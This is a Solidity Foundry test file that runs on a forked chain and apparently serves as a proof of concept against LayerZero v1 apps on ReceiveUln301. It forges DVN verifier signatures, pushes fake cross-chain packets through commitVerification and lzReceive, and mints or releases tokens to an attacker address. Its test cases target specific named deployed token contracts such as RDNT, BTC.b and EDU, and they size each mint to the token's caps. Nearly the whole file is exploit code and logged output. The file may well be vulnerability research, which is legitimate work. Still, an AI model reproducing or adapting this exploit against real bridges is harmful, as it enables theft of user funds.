// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// Forked at block 26,740,000 for #6611 (LayerZero v1 apps on ReceiveUln301, whose DVNs are v2's), by CPerezz:helper-01a2b9b9, from skylenet's MintersBelow.t.sol
// Run: RPC=<archive node> forge test -vv --match-contract Lz1Minters (via_ir = true, optimizer = true, evm_version = cancun)
// A v1 app whose receive library is ReceiveUln301 takes a packet once its DVNs verify it; the executor then calls
// commitVerification, which delivers it through the v1 endpoint. The DVNs are forged as in MintersBelow.t.sol.
interface E1 { function getInboundNonce(uint16, bytes calldata) external view returns (uint64); function getReceiveLibraryAddress(address) external view returns (address); }
interface L301 { function getExecutor(address, uint32) external view returns (address); function commitVerification(bytes calldata, uint256) external; }
interface App1 { function trustedRemoteLookup(uint16) external view returns (bytes memory); function lzEndpoint() external view returns (address); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
contract Lz1Minters is Lz {
    function deliver1(address app, uint16 src, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes memory path = App1(app).trustedRemoteLookup(src); require(path.length == 40, "no trusted remote"); address remote; assembly { remote := shr(96, mload(add(path, 32))) }
        E1 e1 = E1(App1(app).lzEndpoint()); address lib = e1.getReceiveLibraryAddress(app); uint64 n = e1.getInboundNonce(src, path) + 1;
        bytes memory hd = abi.encodePacked(uint8(1), n, uint32(src), bytes32(uint256(uint160(remote))), uint32(101), bytes32(uint256(uint160(app))));
        bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, src); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        uint256 b = t.balanceOf(ME); address ex = L301(lib).getExecutor(app, src); vm.prank(ex); bytes memory e; bool ok;
        (ok, e) = lib.call(abi.encodeCall(L301.commitVerification, (abi.encodePacked(hd, g, m), 2_000_000)));
        if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; }
        if (!ok) emit log_named_bytes("delivery refused", e); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
    // OFTV2 PT_SEND payload: type 0 | bytes32 to | uint64 amountSD, then bytes32 from in later versions (73 bytes; 41 without).
    function oftv2(address app, uint16 src) internal { oftv2(app, src, true); }
    function oftv2(address app, uint16 src, bool withFrom) internal {
        T t = T(App1(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals());
        uint256 want = s == 0 ? 10 ** t.decimals() : s; (bool hasCap, bytes memory cr) = address(t).staticcall(abi.encodeWithSignature("MAX_SUPPLY()"));
        if (hasCap && cr.length == 32) { uint256 cap = abi.decode(cr, (uint256)); emit log_named_uint("token's own cap, whole tokens", cap / 10 ** t.decimals()); if (cap - s < want) want = cap - s; }
        (bool hasWhale, bytes memory wr) = address(t).staticcall(abi.encodeWithSignature("maxWhale()"));
        if (hasWhale && wr.length == 32) { uint256 mw = abi.decode(wr, (uint256)); emit log_named_uint("most one wallet may hold, whole tokens", mw / 10 ** t.decimals()); if (mw < want) want = mw; }
        uint256 sd = want / 10 ** (uint256(t.decimals()) - App1(app).sharedDecimals());
        bytes memory m = withFrom ? abi.encodePacked(uint8(0), bytes32(uint256(uint160(ME))), uint64(sd), bytes32(uint256(0xbeef))) : abi.encodePacked(uint8(0), bytes32(uint256(uint160(ME))), uint64(sd));
        deliver1(app, src, m, true, t); uint256 g = deliver1(app, src, m, false, t);
        emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_d8ba3a43() public { oftv2(0xd8ba3a437aE3e95A9be47dC2bf46a05723DeED89, 102); } // RJV, from BNB Chain
    function test_943af2ec() public { oftv2(0x943Af2ece93118B973c95c2F698EE9D15002e604, 102, false); } // DUEL, from BNB Chain
    function test_f8173a39() public { oftv2(0xf8173a39c56a554837C4C7f104153A005D284D11, 102, false); } // EDU, from BNB Chain
    function test_1b89cb4e() public { oftv2(0x1b89Cb4e324Af944383d70074527C6751CaED01B, 184); } // SKYA, from Base
    function test_137ddb47() public { oftv2(0x137dDB47Ee24EaA998a535Ab00378d6BFa84F893, 110, false); } // RDNT, from Arbitrum
    function test_56c03b8c() public { oftv2(0x56C03B8C4FA80Ba37F5A7b60CAAAEF749bB5b220, 102, false); } // CANTO, from BNB Chain
    function test_2297aebd() public { oftv2(0x2297aEbD383787A160DD0d9F71508148769342E3, 106, false); } // BTC.b, from Avalanche
    function test_dab520da() public { oftv2(0xdAb520DAef5103Bef2dEDA4ECF0De376ef208340, 184); } // GMRT, from Base
    function test_e6828d65() public { oftv2(0xe6828D65bf5023AE1851D90D8783Cc821ba7eeE1, 102, false); } // ABOND, from BNB Chain
    function test_32e7c8a6() public { oftv2(0x32E7c8A6E920A3cf224B678112aC78fDC0FB09D1, 110, false); } // BOO, from Arbitrum
    // OFT (v1) payload: abi.encode(uint16 PT_SEND, bytes toAddress, uint256 amount); it mints in the token's own decimals.
    function oft1(address app, uint16 src) internal {
        T t = T(app); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals());
        bytes memory m = abi.encode(uint16(0), abi.encodePacked(ME), s);
        deliver1(app, src, m, true, t); uint256 g = deliver1(app, src, m, false, t);
        emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_580e933d() public { oft1(0x580E933D90091b9cE380740E3a4A39c67eB85B4c, 110); } // GSWIFT, from Arbitrum
    function test_a10bf0ab() public { oft1(0xa10bf0aBa0C7953F279c4Cb8192d3B5dE5eA56E8, 102); } // TAROT, from BNB Chain
    function test_b299751b() public { oft1(0xB299751B088336E165dA313c33e3195B8c6663A6, 110); } // STAR, from Arbitrum
}
